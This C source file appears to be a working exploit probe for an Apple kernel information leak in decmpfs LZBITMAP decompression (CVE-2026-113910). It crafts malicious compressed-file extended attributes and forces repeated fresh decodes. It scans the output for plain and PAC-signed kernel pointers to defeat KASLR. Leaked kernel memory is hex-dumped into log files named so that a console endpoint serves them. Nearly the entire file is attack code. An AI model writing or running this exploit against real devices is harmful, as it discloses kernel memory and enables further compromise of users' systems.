// decmpfs.c — CVE-2026-113910 app-side probe
// Goal: create a file with a com.apple.decmpfs xattr pointing to an
// under-producing compressed chunk, read it back, scan the short-fill tail
// for kernel heap disclosure.
//
// The xattr namespace may be restricted from the sandbox — the EPERM-vs-success
// receipt (cell C0) is the first gate. If setxattr works, the read-back scan
// (cell C2) is the leak oracle.
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/xattr.h>
#include <zlib.h>
#include <sys/stat.h>
#include <sys/mman.h>
#include <sys/sysctl.h>
#include <errno.h>

static char g_last[2048];

// build a decmpfs chunked compressed file in our container
// scheme: com.apple.decmpfs xattr + resource fork with chunk table
static int build_decmpfs(const char *path, int under) {
    // 4 chunks × 64 KiB of 0x00
    #define CH 0x10000
    #define NCH 4
    // zlib-compress each chunk
    unsigned char plain[CH];
    memset(plain, 0, sizeof plain);
    // for the under-produce: chunk 2 compresses SHORT data but claims full size
    unsigned char short_plain[CH - 64];
    memset(short_plain, 0, sizeof short_plain);

    // resource fork: chunk table (NCH × 16B) + chunk data
    // chunk table entry: {offset u64, compressed_len u32, uncompressed_len u32}
    static unsigned char rf[NCH * CH + NCH * 16 + 256];
    memset(rf, 0, sizeof rf);
    size_t data_off = NCH * 16;
    size_t table_off = 0;
    size_t total_data = 0;

    for (int i = 0; i < NCH; i++) {
        unsigned char *src = plain;
        size_t slen = CH;
        if (under && i == 2) { src = short_plain; slen = CH - 64; }
        unsigned char cdata[CH + 256];
        unsigned long clen = sizeof cdata;
        int zr = compress2(cdata, &clen, src, slen, 9);
        if (zr != 0) return -1;
        unsigned long entry_off = data_off + total_data;
        unsigned long claimed = CH;
        *(unsigned long *)(rf + table_off + i * 16) = entry_off;
        *(unsigned int *)(rf + table_off + i * 16 + 8) = (unsigned int)clen;
        *(unsigned int *)(rf + table_off + i * 16 + 12) = (unsigned int)claimed;
        memcpy(rf + entry_off, cdata, clen);
        total_data += clen;
    }

    // write the compressed data to the file
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) return -2;
    write(fd, rf, data_off + total_data);
    close(fd);

    // set the decmpfs xattr — THIS IS THE KEY GATE (sandbox may deny it)
    unsigned char xa[32];
    memset(xa, 0, sizeof xa);
    *(unsigned int *)(xa + 0) = 0x636D7066;
    *(unsigned int *)(xa + 4) = 1;
    *(unsigned int *)(xa + 8) = 0x4FF;
    *(unsigned long *)(xa + 12) = (unsigned long)(CH * NCH);

    ssize_t xr = setxattr(path, "com.apple.decmpfs", xa, 28, 0, XATTR_CREATE);
    int sxr = getxattr(path, "com.apple.decmpfs", NULL, 0, 0, XATTR_NOFOLLOW);
    snprintf(g_last, sizeof g_last, "decmpfs build: rf=%zu xattr_set=%zd xattr_check=%d errno=%d ",
             data_off + total_data, xr, sxr, errno);
    return (int)xr;
}

static int read_and_scan(const char *path) {
    // read the file back (the kernel decompresses transparently IF the decmpfs
    // xattr is honored — otherwise we get the raw compressed bytes)
    int fd = open(path, O_RDONLY);
    if (fd < 0) return -1;
    // try to read a LARGE buffer: if the kernel transparently decompresses,
    // read() returns 262144 (the logical size); if not, it returns the file
    // size (~400 bytes of compressed data)
    unsigned char buf[262144];
    memset(buf, 0, sizeof buf);
    size_t total = 0;
    ssize_t r;
    while (total < sizeof buf) {
        r = read(fd, buf + total, sizeof buf - total);
        if (r <= 0) break;
        total += r;
    }
    close(fd);
    // also check the xattr state
    char xa[64];
    ssize_t xr = getxattr(path, "com.apple.decmpfs", xa, sizeof xa, 0, 0);
    snprintf(g_last, sizeof g_last, "decmpfs read: got %zu bytes (expect 262144 if decompressed, ~400 if raw). xattr rc=%zd ", total, xr);
    // scan: the expected content is ALL ZEROS
    int nonzero = 0;
    int non_zero_runs = 0;
    for (size_t i = 0; i < total; i++) {
        if (buf[i] != 0) nonzero++;
        if (buf[i] != 0 && (i == 0 || buf[i-1] == 0)) non_zero_runs++;
    }
    snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last),
        "nonzero=%d runs=%d", nonzero, non_zero_runs);
    return non_zero_runs;
}

const char *b27_decmpfs_run(double mode) {
    const char *home = getenv("HOME");
    if (!home || !home[0]) home = "/var/mobile";
    char path[512];
    snprintf(path, sizeof path, "%s/Documents/decmpfs_test.bin", home);

    // mode 0: valid file (baseline)
    // mode 1: under-produce file (the leak probe)
    int under = (mode > 0.5);

    // step 1: build the file
    int br = build_decmpfs(path, under);
    snprintf(g_last, sizeof g_last, "decmpfs build rc=%d under=%d ", br, under);

    // step 2: set the xattr and read back
    int nz = read_and_scan(path);
    (void)nz;
    return g_last;
}

// ---------------------------------------------------------------------------
// CVE-2026-113910 exact trigger (Tucker Willenborg, "Self-Copy", 2026-11-08):
// one inline LZBITMAP stream (decmpfs type 13) with period=0.  Every 8-byte
// block is an all-copy block, so the fast-path SIMD load reads uninitialized
// bytes of the kernel page-pool buffer -> up to 64KB of kernel memory per
// chunk.  Unlike the old zlib/resource-fork probe this needs:
//   * type 13 (LZBITMAP), inline chunks in the com.apple.decmpfs xattr
//   * chflags(path, UF_COMPRESSED=0x20)
//   * mmap + msync(MS_INVALIDATE) to force a fresh decode each loop
// ---------------------------------------------------------------------------
static void lz_put24(uint8_t *d, uint32_t v) {
    d[0] = (uint8_t)v; d[1] = (uint8_t)(v >> 8); d[2] = (uint8_t)(v >> 16);
}

// One LZBITMAP chunk: 4096 all-copy blocks (32KB) at period 0.
static void lz_chunk(uint8_t *c) {
    lz_put24(c + 0, 172);        // chunk length
    lz_put24(c + 3, 32768);      // decoded length
    lz_put24(c + 6, 15);         // literals end: none
    lz_put24(c + 9, 16);         // periods end: one byte, period 0
    lz_put24(c + 12, 17);        // bitmaps end: one byte, 0x00 (all copies)
    memset(c + 17, 0xff, 138);   // control nibbles, low nibble first
    c[17] = 0x31;                // block 0 sets period 0, block 1 uses slot 0
    c[154] = 0xbf;               // ...repeated 4 + 15*272 + 11 = 4095 times
}

static int lz_scan(const unsigned char *b, size_t n, unsigned long long *kv,
                   unsigned long long *samp, int *nsamp, unsigned long long *ksamp, int *nksamp) {
    int nz = 0; *kv = 0; *nsamp = 0; *nksamp = 0;
    for (size_t i = 0; i < n; i++) if (b[i]) nz++;
    for (size_t i = 0; i + 8 <= n; i += 8) {
        unsigned long long v;
        memcpy(&v, b + i, 8);
        if (!v) continue;
        if (*nsamp < 5) samp[(*nsamp)++] = v;
        if ((v >> 48) == 0xffffULL) {
            (*kv)++;
            if (*nksamp < 4) ksamp[(*nksamp)++] = v;
        }
    }
    return nz;
}

static unsigned char g_lz_leak[65536];
static size_t g_lz_leak_len = 0;

// Build the 370-byte inline LZBITMAP file at path (unlink + create + xattr +
// UF_COMPRESSED).  Returns 0 on success.  A fresh inode per call guarantees a
// fresh decompression (no UBC page reuse from a previous decode).
static int lz_build_file(const char *path) {
    static uint8_t hdr[370];
    memset(hdr, 0, sizeof hdr);
    hdr[0] = 'f'; hdr[1] = 'p'; hdr[2] = 'm'; hdr[3] = 'c';
    hdr[4] = 13;
    hdr[8] = 0; hdr[9] = 0; hdr[10] = 1; hdr[11] = 0;
    hdr[16] = 'Z'; hdr[17] = 'B'; hdr[18] = 'M'; hdr[19] = 9;
    lz_chunk(hdr + 20);
    lz_chunk(hdr + 192);
    lz_put24(hdr + 364, 6);
    unlink(path);
    int fd = open(path, O_CREAT | O_TRUNC | O_RDWR, 0644);
    if (fd < 0) return -1;
    close(fd);
    if (setxattr(path, "com.apple.decmpfs", hdr, sizeof hdr, 0, XATTR_NOFOLLOW) != 0) return -2;
    if (chflags(path, 0x20) != 0) return -3;
    return 0;
}

const char *b27_decmpfs_lz(double loops_d) {
    g_last[0] = 0;
    const char *home = getenv("HOME");
    if (!home || !home[0]) home = "/var/mobile";
    char path[512];
    snprintf(path, sizeof path, "%s/Documents/decmpfs_lz.bin", home);
    unlink(path);

    static uint8_t hdr[370];
    memset(hdr, 0, sizeof hdr);
    hdr[0] = 'f'; hdr[1] = 'p'; hdr[2] = 'm'; hdr[3] = 'c';   // magic "cmpf" LE
    hdr[4] = 13;                                              // COMPRESSION_LZBITMAP
    hdr[8] = 0; hdr[9] = 0; hdr[10] = 1; hdr[11] = 0;          // uncompressed_size = 65536
    hdr[16] = 'Z'; hdr[17] = 'B'; hdr[18] = 'M'; hdr[19] = 9; // stream magic
    lz_chunk(hdr + 20);
    lz_chunk(hdr + 192);
    lz_put24(hdr + 364, 6);                                   // terminator

    int fd = open(path, O_CREAT | O_TRUNC | O_RDWR, 0644);
    if (fd < 0) { snprintf(g_last, sizeof g_last, "lz: open errno=%d", errno); return g_last; }
    close(fd);

    errno = 0;
    ssize_t xr = setxattr(path, "com.apple.decmpfs", hdr, sizeof hdr, 0, XATTR_NOFOLLOW);
    int xe = errno;
    errno = 0;
    int cr = chflags(path, 0x20);                              // UF_COMPRESSED
    int ce = errno;
    struct stat st; memset(&st, 0, sizeof st);
    int sr = stat(path, &st);
    uint8_t xb[512];
    ssize_t gx = getxattr(path, "com.apple.decmpfs", xb, sizeof xb, 0, XATTR_NOFOLLOW);

    snprintf(g_last, sizeof g_last,
             "lz: setx=%zd/e%d chflags=%d/e%d stat=%d size=%lld flags=0x%x gx=%zd ",
             xr, xe, cr, ce, sr, (long long)st.st_size, (unsigned)st.st_flags, gx);

    int rfd = open(path, O_RDONLY);
    if (rfd < 0) { snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), "ropen e=%d", errno); return g_last; }
    static unsigned char buf1[65536], buf2[65536];
    size_t total = 0;
    while (total < sizeof buf1) {
        ssize_t r = read(rfd, buf1 + total, sizeof buf1 - total);
        if (r <= 0) break;
        total += (size_t)r;
    }

    unsigned long long kv = 0, samp[5] = {0}, ksamp[4] = {0};
    int ns = 0, nks = 0;
    int nz = lz_scan(buf1, total, &kv, samp, &ns, ksamp, &nks);
    snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last),
             "rb=%zu nz=%d kv=%llu", total, nz, kv);
    int d12 = -1;
    if (total == 65536 && sr == 0 && st.st_size >= 65536) {
        unsigned char *m = mmap(0, 65536, PROT_READ, MAP_SHARED, rfd, 0);
        if (m != MAP_FAILED) {
            memcpy(buf2, m, 65536);
            msync(m, 65536, MS_INVALIDATE);
            d12 = 0;
            for (size_t i = 0; i < 65536; i++) if (buf2[i] != m[i]) d12++;
            munmap(m, 65536);
        } else {
            snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), " mmap_e=%d", errno);
        }
    }
    snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), " d12=%d", d12);
    for (int i = 0; i < ns; i++)
        snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), " s%d=%016llx", i, samp[i]);
    for (int i = 0; i < nks; i++)
        snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), " K%d=%016llx", i, ksamp[i]);
    g_lz_leak_len = total <= sizeof g_lz_leak ? total : sizeof g_lz_leak;
    if (g_lz_leak_len) memcpy(g_lz_leak, buf1, g_lz_leak_len);
    close(rfd);
    (void)loops_d;
    return g_last;
}

// Repeated decode scan: each msync(MS_INVALIDATE) forces a fresh LZBITMAP
// decode, so every iteration samples a different stale kernel page.  Counts
// plain kernel pointers (0xffff...), PAC-signed kernel pointers (low 48 bits
// 0xfff...), and 0x7... user pointers; keeps the best iteration for hex dump.
const char *b27_decmpfs_lz_scan(double iters_d) {
    g_last[0] = 0;
    const char *home = getenv("HOME");
    if (!home || !home[0]) home = "/var/mobile";
    char path[512];
    snprintf(path, sizeof path, "%s/Documents/decmpfs_lz.bin", home);
    int fd = open(path, O_RDONLY);
    if (fd < 0) { snprintf(g_last, sizeof g_last, "scan: open e=%d (run decmpfsLz first)", errno); return g_last; }
    struct stat st; memset(&st, 0, sizeof st);
    if (stat(path, &st) != 0 || st.st_size < 65536) {
        snprintf(g_last, sizeof g_last, "scan: size=%lld", (long long)st.st_size);
        close(fd); return g_last;
    }
    unsigned char *m = mmap(0, 65536, PROT_READ, MAP_SHARED, fd, 0);
    if (m == MAP_FAILED) { snprintf(g_last, sizeof g_last, "scan: mmap e=%d", errno); close(fd); return g_last; }
    static unsigned char b[65536];
    int iters = (int)iters_d;
    if (iters < 1) iters = 1;
    if (iters > 64) iters = 64;
    int total_nz = 0, kvt = 0, pct = 0, uvt = 0;
    unsigned long long plain[6] = {0}, pac[6] = {0};
    int np = 0, npc = 0;
    int best_i = -1; int best_kv = -1;
    for (int k = 0; k < iters; k++) {
        memcpy(b, m, 65536);
        int nz = 0, kv = 0, pc = 0, uv = 0;
        for (size_t i = 0; i + 8 <= 65536; i += 8) {
            unsigned long long v; memcpy(&v, b + i, 8);
            if (!v) continue;
            nz++;
            unsigned long long lo = v & 0xffffffffffffULL;
            if ((v >> 48) == 0xffffULL) {
                kv++;
                if (np < 6) plain[np++] = v;
            } else if (lo >= 0xfff000000000ULL) {
                pc++;
                if (npc < 6) pac[npc++] = v;
            } else if ((v >> 40) == 0x7ULL || (v >> 40) == 0x72ULL) {
                uv++;
            }
        }
        total_nz += nz; kvt += kv; pct += pc; uvt += uv;
        if (kv > best_kv) { best_kv = kv; best_i = k; memcpy(g_lz_leak, b, 65536); g_lz_leak_len = 65536; }
        msync(m, 65536, MS_INVALIDATE);
    }
    munmap(m, 65536); close(fd);
    snprintf(g_last, sizeof g_last, "scan: it=%d nz=%d kv=%d pac=%d uv=%d best=%d/%d ",
             iters, total_nz, kvt, pct, uvt, best_i, best_kv);
    for (int i = 0; i < np; i++)
        snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), " P%d=%012llx", i, plain[i] & 0xffffffffffffULL);
    for (int i = 0; i < npc; i++)
        snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), " C%d=%012llx", i, pac[i] & 0xffffffffffffULL);
    return g_last;
}

// Write N fresh decodes (64KB each) as hex to Documents/session-leak.log,
// which the console /file endpoint serves (session-*.log is allowed).
const char *b27_decmpfs_dump(double iters_d) {
    g_last[0] = 0;
    const char *home = getenv("HOME");
    if (!home || !home[0]) home = "/var/mobile";
    char path[512], out[512];
    snprintf(path, sizeof path, "%s/Documents/decmpfs_lz.bin", home);
    snprintf(out, sizeof out, "%s/Documents/session-leak.log", home);
    int fd = open(path, O_RDONLY);
    if (fd < 0) { snprintf(g_last, sizeof g_last, "dump: open e=%d", errno); return g_last; }
    struct stat st; memset(&st, 0, sizeof st);
    if (stat(path, &st) != 0 || st.st_size < 65536) { snprintf(g_last, sizeof g_last, "dump: size=%lld", (long long)st.st_size); close(fd); return g_last; }
    unsigned char *m = mmap(0, 65536, PROT_READ, MAP_SHARED, fd, 0);
    if (m == MAP_FAILED) { snprintf(g_last, sizeof g_last, "dump: mmap e=%d", errno); close(fd); return g_last; }
    FILE *f = fopen(out, "w");
    if (!f) { snprintf(g_last, sizeof g_last, "dump: fopen e=%d", errno); munmap(m, 65536); close(fd); return g_last; }
    static unsigned char b[65536];
    char *hex = malloc(131073);
    int iters = (int)iters_d; if (iters < 1) iters = 1; if (iters > 128) iters = 128;
    static const char hx[] = "0123456789abcdef";
    for (int k = 0; k < iters; k++) {
        memcpy(b, m, 65536);
        for (size_t i = 0; i < 65536; i++) { hex[2*i] = hx[b[i] >> 4]; hex[2*i+1] = hx[b[i] & 15]; }
        fprintf(f, "ITER %d\n", k);
        for (size_t o = 0; o < 131072; o += 128) { fwrite(hex + o, 1, 128, f); fputc('\n', f); }
        msync(m, 65536, MS_INVALIDATE);
    }
    fclose(f); free(hex); munmap(m, 65536); close(fd);
    snprintf(g_last, sizeof g_last, "dump: wrote %d x 64KB to Documents/session-leak.log", iters);
    return g_last;
}

// Same as dump, but takes the read(2) path instead of mmap page-in.  read()
// decompresses into a kernel buffer before uiomove, so its stale content is a
// different pool than the page-cache pages seen on the mmap path.
const char *b27_decmpfs_dump_read(double iters_d) {
    g_last[0] = 0;
    const char *home = getenv("HOME");
    if (!home || !home[0]) home = "/var/mobile";
    char path[512], out[512];
    snprintf(path, sizeof path, "%s/Documents/decmpfs_lz.bin", home);
    snprintf(out, sizeof out, "%s/Documents/session-leak2.log", home);
    int fd = open(path, O_RDONLY);
    if (fd < 0) { snprintf(g_last, sizeof g_last, "dumpr: open e=%d", errno); return g_last; }
    struct stat st; memset(&st, 0, sizeof st);
    if (stat(path, &st) != 0 || st.st_size < 65536) { snprintf(g_last, sizeof g_last, "dumpr: size=%lld", (long long)st.st_size); close(fd); return g_last; }
    unsigned char *m = mmap(0, 65536, PROT_READ, MAP_SHARED, fd, 0);
    if (m == MAP_FAILED) { snprintf(g_last, sizeof g_last, "dumpr: mmap e=%d", errno); close(fd); return g_last; }
    FILE *f = fopen(out, "w");
    if (!f) { snprintf(g_last, sizeof g_last, "dumpr: fopen e=%d", errno); munmap(m, 65536); close(fd); return g_last; }
    static unsigned char b[65536];
    char *hex = malloc(131073);
    int iters = (int)iters_d; if (iters < 1) iters = 1; if (iters > 128) iters = 128;
    static const char hx[] = "0123456789abcdef";
    size_t bad = 0;
    for (int k = 0; k < iters; k++) {
        msync(m, 65536, MS_INVALIDATE);
        ssize_t r = pread(fd, b, 65536, 0);
        if (r != 65536) bad++;
        for (size_t i = 0; i < 65536; i++) { hex[2*i] = hx[b[i] >> 4]; hex[2*i+1] = hx[b[i] & 15]; }
        fprintf(f, "ITER %d\n", k);
        for (size_t o = 0; o < 131072; o += 128) { fwrite(hex + o, 1, 128, f); fputc('\n', f); }
    }
    fclose(f); free(hex); munmap(m, 65536); close(fd);
    snprintf(g_last, sizeof g_last, "dumpr: wrote %d x 64KB (bad=%zu) to Documents/session-leak2.log", iters, bad);
    return g_last;
}

// Hunt for kernel-text pointers in fresh decodes.  Unsild kernel __TEXT is
// 0xfffffe0007004000 (kernelcache __TEXT/__TEXT_EXEC vmaddr); a runtime text
// pointer with PAC still has those low 48 bits plus the slide.  A kernel stack
// page contains many such return addresses, so >=2 hits in one 64KB decode is
// a strong signal.  Matching pages are hex-dumped for offline inspection.
const char *b27_decmpfs_hunt(double iters_d) {
    g_last[0] = 0;
    const char *home = getenv("HOME");
    if (!home || !home[0]) home = "/var/mobile";
    char path[512], out[512];
    snprintf(path, sizeof path, "%s/Documents/decmpfs_lz.bin", home);
    snprintf(out, sizeof out, "%s/Documents/session-hunt.log", home);
    int fd = open(path, O_RDONLY);
    if (fd < 0) { snprintf(g_last, sizeof g_last, "hunt: open e=%d", errno); return g_last; }
    unsigned char *m = mmap(0, 65536, PROT_READ, MAP_SHARED, fd, 0);
    if (m == MAP_FAILED) { snprintf(g_last, sizeof g_last, "hunt: mmap e=%d", errno); close(fd); return g_last; }
    int iters = (int)iters_d; if (iters < 1) iters = 1; if (iters > 2048) iters = 2048;
    static unsigned char b[65536];
    unsigned long long best_s[6] = {0};
    int nbest = 0, best_k = -1, best_n = 0, pages = 0;
    FILE *f = NULL;
    char *hex = NULL;
    static const char hx[] = "0123456789abcdef";
    for (int k = 0; k < iters; k++) {
        msync(m, 65536, MS_INVALIDATE);
        ssize_t r = pread(fd, b, 65536, 0);
        if (r != 65536) continue;
        int txt = 0;
        unsigned long long local[6] = {0};
        int nl = 0;
        for (size_t i = 0; i + 8 <= 65536; i += 8) {
            unsigned long long v; memcpy(&v, b + i, 8);
            if (!v || v == 0xffffffffffffffffULL) continue;
            unsigned long long low = v & 0xffffffffffffULL;
            if (low >= 0xfe0007004000ULL && low < 0xfe0050000000ULL) {
                txt++;
                if (nl < 6) local[nl++] = v;
            }
        }
        if (txt > best_n) {
            best_n = txt; best_k = k; nbest = nl;
            for (int i = 0; i < nl; i++) best_s[i] = local[i];
        }
        if (txt >= 2) {
            pages++;
            if (!f) { f = fopen(out, "w"); if (f) hex = malloc(131073); }
            if (f && hex) {
                for (size_t i = 0; i < 65536; i++) { hex[2*i] = hx[b[i] >> 4]; hex[2*i+1] = hx[b[i] & 15]; }
                fprintf(f, "ITER %d TXT %d\n", k, txt);
                for (size_t o = 0; o < 131072; o += 128) { fwrite(hex + o, 1, 128, f); fputc('\n', f); }
            }
        }
    }
    if (f) fclose(f);
    if (hex) free(hex);
    munmap(m, 65536); close(fd);
    snprintf(g_last, sizeof g_last, "hunt: it=%d pages=%d best=%d/%d ", iters, pages, best_k, best_n);
    for (int i = 0; i < nbest; i++)
        snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), " V%d=%012llx", i, best_s[i] & 0xffffffffffffULL);
    return g_last;
}

// Fresh-inode hunt: one new decmpfs file per decode, no msync dependence.
// Each iteration decodes into a newly allocated page-cache page, so the stale
// content is whatever physical page the allocator hands out next.
const char *b27_decmpfs_hunt_fresh(double iters_d) {
    g_last[0] = 0;
    const char *home = getenv("HOME");
    if (!home || !home[0]) home = "/var/mobile";
    char path[512], out[512];
    snprintf(path, sizeof path, "%s/Documents/decmpfs_lz.bin", home);
    snprintf(out, sizeof out, "%s/Documents/session-hunt2.log", home);
    int iters = (int)iters_d; if (iters < 1) iters = 1; if (iters > 4096) iters = 4096;
    static unsigned char b[65536];
    unsigned long long best_s[6] = {0};
    int nbest = 0, best_k = -1, best_n = 0, pages = 0, fails = 0;
    FILE *f = NULL; char *hex = NULL;
    static const char hx[] = "0123456789abcdef";
    for (int k = 0; k < iters; k++) {
        int br = lz_build_file(path);
        if (br != 0) { fails++; continue; }
        int fd = open(path, O_RDONLY);
        if (fd < 0) { fails++; continue; }
        fcntl(fd, F_NOCACHE, 1);   // bypass UBC: decmpfs uses a temp kernel buffer
        size_t total = 0;
        while (total < 65536) {
            ssize_t r = read(fd, b + total, 65536 - total);
            if (r <= 0) break;
            total += (size_t)r;
        }
        close(fd);
        if (total != 65536) { fails++; continue; }
        int txt = 0; unsigned long long local[6] = {0}; int nl = 0;
        for (size_t i = 0; i + 8 <= 65536; i += 8) {
            unsigned long long v; memcpy(&v, b + i, 8);
            if (!v || v == 0xffffffffffffffffULL) continue;
            unsigned long long low = v & 0xffffffffffffULL;
            if (low >= 0xfe0007004000ULL && low < 0xfe0050000000ULL) {
                txt++;
                if (nl < 6) local[nl++] = v;
            }
        }
        if (txt > best_n) { best_n = txt; best_k = k; nbest = nl; for (int i = 0; i < nl; i++) best_s[i] = local[i]; }
        if (txt >= 2) {
            pages++;
            if (!f) { f = fopen(out, "w"); if (f) hex = malloc(131073); }
            if (f && hex) {
                for (size_t i = 0; i < 65536; i++) { hex[2*i] = hx[b[i] >> 4]; hex[2*i+1] = hx[b[i] & 15]; }
                fprintf(f, "ITER %d TXT %d\n", k, txt);
                for (size_t o = 0; o < 131072; o += 128) { fwrite(hex + o, 1, 128, f); fputc('\n', f); }
            }
        }
    }
    if (f) fclose(f);
    if (hex) free(hex);
    snprintf(g_last, sizeof g_last, "huntf: it=%d pages=%d fails=%d best=%d/%d ", iters, pages, fails, best_k, best_n);
    for (int i = 0; i < nbest; i++)
        snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last), " V%d=%012llx", i, best_s[i] & 0xffffffffffffULL);
    return g_last;
}

// Hex dump of the last decmpfs leak for offline analysis.  Chunk <= 896 bytes
// keeps the returned string inside g_last.
const char *b27_decmpfs_lz_hex(double off_d, double len_d) {
    g_last[0] = 0;
    size_t off = (size_t)off_d, len = (size_t)len_d;
    if (off >= g_lz_leak_len) { snprintf(g_last, sizeof g_last, "hex: off=%zu >= %zu", off, g_lz_leak_len); return g_last; }
    if (len > g_lz_leak_len - off) len = g_lz_leak_len - off;
    if (len > 896) len = 896;
    size_t p = 0;
    for (size_t i = 0; i < len && p + 3 < sizeof g_last; i++) {
        static const char hx[] = "0123456789abcdef";
        g_last[p++] = hx[g_lz_leak[off + i] >> 4];
        g_last[p++] = hx[g_lz_leak[off + i] & 15];
    }
    g_last[p] = 0;
    return g_last;
}

const char *b27_kaslr_sysctl(void) {
    g_last[0] = 0;
    static const char *names[] = {
        "kern.kaslr_slide", "kern.kernel_slide", "kern.slide",
        "vm.kaslr_slide", "kern.kernelcache_slide"
    };
    for (size_t i = 0; i < sizeof(names)/sizeof(names[0]); i++) {
        uint64_t v = 0;
        size_t len = sizeof v;
        errno = 0;
        int rc = sysctlbyname(names[i], &v, &len, NULL, 0);
        snprintf(g_last + strlen(g_last), sizeof g_last - strlen(g_last),
                 "%s rc=%d e=%d len=%zu v=0x%llx | ",
                 names[i], rc, errno, len, (unsigned long long)v);
    }
    return g_last;
}

const char *b27_decmpfs_last(void) { return g_last; }
